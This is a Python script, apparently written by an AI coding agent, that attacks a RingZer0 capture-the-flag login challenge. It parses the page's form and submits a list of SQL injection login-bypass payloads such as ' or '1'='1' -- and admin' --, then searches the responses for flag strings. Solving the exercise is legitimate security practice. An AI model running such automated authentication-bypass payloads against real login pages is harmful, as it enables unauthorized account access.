#!/usr/bin/env python3
import re
import sys
from html import unescape

import requests


BASE = "http://challenges.ringzer0ctf.com:10003/"
NONCE = sys.argv[1] if len(sys.argv) > 1 else "codex-recon"


def brief(text):
    text = re.sub(r"\s+", " ", text)
    return text[:500]


def extract_forms(html):
    forms = []
    for form in re.findall(r"(?is)<form\b.*?</form>", html):
        action = re.search(r"(?is)<form\b[^>]*action=['\"]?([^'\">\s]*)", form)
        method = re.search(r"(?is)<form\b[^>]*method=['\"]?([^'\">\s]*)", form)
        inputs = []
        for tag in re.findall(r"(?is)<input\b[^>]*>", form):
            name = re.search(r"(?is)\bname=['\"]?([^'\">\s]*)", tag)
            value = re.search(r"(?is)\bvalue=['\"]?([^'\">]*)", tag)
            typ = re.search(r"(?is)\btype=['\"]?([^'\">\s]*)", tag)
            if name:
                inputs.append(
                    {
                        "name": unescape(name.group(1)),
                        "value": unescape(value.group(1)) if value else "",
                        "type": unescape(typ.group(1)) if typ else "text",
                    }
                )
        forms.append(
            {
                "action": unescape(action.group(1)) if action else "",
                "method": method.group(1).lower() if method else "get",
                "inputs": inputs,
            }
        )
    return forms


def request_form(session, form, values):
    url = requests.compat.urljoin(BASE, form["action"] or BASE)
    data = {}
    for item in form["inputs"]:
        data[item["name"]] = values.get(item["name"], item["value"])
    if form["method"] == "post":
        return session.post(url, data=data, timeout=10, allow_redirects=True)
    return session.get(url, params=data, timeout=10, allow_redirects=True)


def main():
    s = requests.Session()
    r = s.get(BASE, timeout=10)
    print(f"NONCE={NONCE}")
    print(f"GET {BASE} status={r.status_code} final={r.url} len={len(r.text)}")
    print(f"HEADERS server={r.headers.get('server')} content_type={r.headers.get('content-type')}")
    print("BODY_BRIEF", brief(r.text))
    forms = extract_forms(r.text)
    print(f"FORMS={len(forms)}")
    for i, form in enumerate(forms):
        print(f"FORM[{i}] method={form['method']} action={form['action']} inputs={form['inputs']}")

    if not forms:
        return
    form = forms[0]
    names = [x["name"] for x in form["inputs"] if x["type"] not in ("submit", "button")]
    user_field = next((n for n in names if "user" in n.lower() or "login" in n.lower()), names[0])
    pass_field = next((n for n in names if "pass" in n.lower()), names[1] if len(names) > 1 else names[0])
    payloads = [
        ("classic_comment", "' or '1'='1' -- ", "x"),
        ("classic_hash", "' or '1'='1' #", "x"),
        ("admin_comment", "admin' -- ", "x"),
        ("admin_hash", "admin' #", "x"),
        ("admin_or", "admin' or '1'='1' -- ", "x"),
        ("both_or", "' or 1=1 -- ", "' or 1=1 -- "),
        ("quote_probe", "'", "x"),
    ]
    flag_re = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*()+,./:;<=>?\\[\\]`|~'\"-]+")
    for label, user, pw in payloads:
        values = {user_field: user, pass_field: pw}
        rr = request_form(s, form, values)
        found = flag_re.findall(rr.text)
        print(f"TRY {label} status={rr.status_code} final={rr.url} len={len(rr.text)} flags={found}")
        print("RESP_BRIEF", brief(rr.text))


if __name__ == "__main__":
    main()
